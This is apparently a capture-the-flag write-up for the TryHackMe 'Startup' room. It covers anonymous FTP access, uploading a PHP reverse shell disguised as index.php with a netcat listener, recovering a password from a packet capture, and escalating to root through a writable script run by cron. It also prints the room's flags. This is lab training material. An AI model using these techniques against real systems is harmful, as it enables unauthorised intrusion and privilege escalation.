# Startup

**THM Room name: Startup**

First of all, I saved the target IP into the `/etc/hosts` file with the hostname `lol.lol`.

I ran an Nmap scan on the host:

```bash
nmap -sC -sV 10.48.130.169 -oN nmap.txt
```

and found ports `21`, `22`, and `80`.

The scan showed:

```text
21/tcp open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| drwxrwxrwx    2 65534    65534        4096 Nov 12  2020 ftp [NSE: writeable]
| -rw-r--r--    1 0        0          251631 Nov 12  2020 important.jpg
|_-rw-r--r--    1 0        0             208 Nov 12  2020 notice.txt
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to 10.48.95.244
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 1
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 b9:a6:0b:84:1d:22:01:a4:01:30:48:43:61:2b:ab:94 (RSA)
|   256 ec:13:25:8c:18:20:36:e6:ce:91:0e:16:26:eb:a2:be (ECDSA)
|_  256 a2:ff:2a:72:81:aa:a2:9f:55:a4:dc:92:23:e6:b4:3f (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Maintenance
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

We could see the `ftp-anon` result because I used the `-sC` option, and it ran a script.  
That meant I could literally log in to the FTP server using anonymous credentials.

That being said, I checked the web application too and tried looking at the source code with `Ctrl+U`, but unfortunately there was nothing interesting there.

I logged in to FTP:

```bash
ftp 10.48.130.169
```

and used anonymous login:

```text
Name (10.48.130.169:root): Anonymous
Password: anything
```

That worked.

Then I ran `dir` in the FTP shell and found two files that looked helpful, so I pulled them to my attack box:

```bash
mget important.jpg notice.txt
```

After examining them, I figured out that the JPG was just an Among Us meme, and `notice.txt` was basically a warning to people uploading memes to the FTP server. It also mentioned that **Maya is looking pretty sus**, which was probably a username I could use later.

I also ran `ls -la` to check for hidden files, and there was a `.test.log`, but it was useless.

Then I did a web directory brute force with Gobuster:

```bash
gobuster dir -u http://lol.lol -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt | tee gobuster.txt
```

and found a `/files` directory, which had the same two files I had already downloaded. Nothing really new there.

At that point, I thought: why not upload a PHP reverse shell?

I used the Pentestmonkey shell:

```text
https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php
```

I downloaded it with `wget` and renamed it so it did not look so suspicious:

```bash
wget https://raw.githubusercontent.com/pentestmonkey/php-reverse-shell/master/php-reverse-shell.php
mv php-reverse-shell.php index.php
```

Then I went back to FTP and uploaded `index.php`, which was the reverse shell. I was not able to put it in the home directory of the FTP server, but I could upload it into the `/ftp` directory, which was good enough.

After that, I set up a listener on my attack box:

```bash
nc -lvnp 54321
```

Then I opened the uploaded file in the browser, and the connection came back. That gave me the shell.

The callback looked like this:

```text
Connection received on 10.48.130.169 58538
Linux startup 4.4.0-190-generic #220-Ubuntu SMP Fri Aug 28 23:02:15 UTC 2020 x86_64 x86_64 x86_64 GNU/Linux
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
```

So yeah, we were `www-data`.

The shell was not stable, so I had to stabilize it. I used the usual trick:

```bash
python -c "import pty; pty.spawn('/bin/bash')"
```

Then I pressed `Ctrl+Z` out of the shell, and on my host I ran:

```bash
stty raw -echo && fg
```

After pressing Enter twice, I finally had a stable shell.

Then I checked `/home/` and found there was a user called `Lennie`.

I also checked the current home directory and found a `recipe.txt` file. It said:

```text
Someone asked what our main ingredient to our spice soup is today. I figured I can't keep it a secret forever and told him it was love.
```

So that was the answer to the first question:

```text
love
```

Now I had to find `user.txt` and `root.txt`.

I tried `locate user.txt`, but that gave me nothing, so I assumed it was probably inside Lennie's directory.

While checking what was available in the main home directory, I found an `incidents` directory, and inside it there was a `suspicious.pcapng` file.

That immediately looked like something important.

I tried using `tcpdump -r`, but that did not work because it usually requires root privileges. So I had to download the file to my local attack box instead.

I used a simple Python web server:

```bash
python -m SimpleHTTPServer
```

and then on my local box I downloaded the file:

```bash
wget http://lol.lol:8000/suspicious.pcapng
```

Then I opened it in Wireshark:

```bash
wireshark -r suspicious.pcapng
```

After searching through the packet data and following a TCP stream, I found that the commands captured in the traffic were kind of similar, and at the end the user had tried to log in as root or another user with the password:

```text
c4ntg3t3n0ughsp1c3
```

It did not work for root, so I thought maybe it would work for Lennie.

I tried:

```bash
su Lennie
```

and entered the password.

Boom, it worked.

After exploring Lennie's home directory, I got the user flag:

```text
THM{03ce3d619b80ccbfb3b7fc81e46c0e79}
```

Now all that remained was the root flag.

In the `documents` directory there were three useless `.txt` files, but they were honestly kind of funny and still related to the room:

```text
I got banned from your library for moving the "C programming language" book into the horror section. Is there a way I can appeal? --Lennie
Shoppinglist: Cyberpunk 2077 | Milk | Dog food
Reminders: Talk to Inclinant about our lacking security, hire a web developer, delete incident logs.
```

They did not help much, but they were a nice little hint about the system.

Then I checked the `scripts` directory inside Lennie's home directory, and it contained two files:

```text
planner.sh
startup_lists.txt
```

When I looked at `planner.sh`, it contained:

```bash
#!/bin/bash
echo $LIST > /home/lennie/scripts/startup_list.txt
/etc/print.sh
```

That was interesting.

Then I looked at `/etc/print.sh`:

```bash
#!/bin/bash
echo "Done!"
```

So it did nothing except print `Done!` when executed.

I also checked the permissions and saw that the file was owned by Lennie and had read/write/execute permissions:

```bash
ls -l /etc/print.sh
```

```text
-rwx------ 1 lennie lennie 25 Nov 12  2020 /etc/print.sh
```

At that point I started thinking this might be the path to root.

I tried manipulating it by adding random commands into it.

The current time on my local box was:

```bash
date
```

```text
Thu Jun 18 13:17:44 UTC 2026
```

Then I checked the modification time of `startup_list.txt`:

```text
-rw-r--r-- 1 root root  1 Jun 18 13:17 startup_list.txt
```

That timing was the big clue. It meant there was a root cron job I did not have access to, and it was executing this file every minute or so.

Since I could write to `/etc/print.sh`, I decided to alter it.

Then I watched the startup list file:

```bash
watch ls -l startup_list.txt
```

and saw the timestamp update.

That meant it had been executed again.

Finally, I read the file:

```bash
cat startup_list.txt
```

and got the root flag:

```text
THM{f963aaa6a430f210222158ae15c3d76d}
```
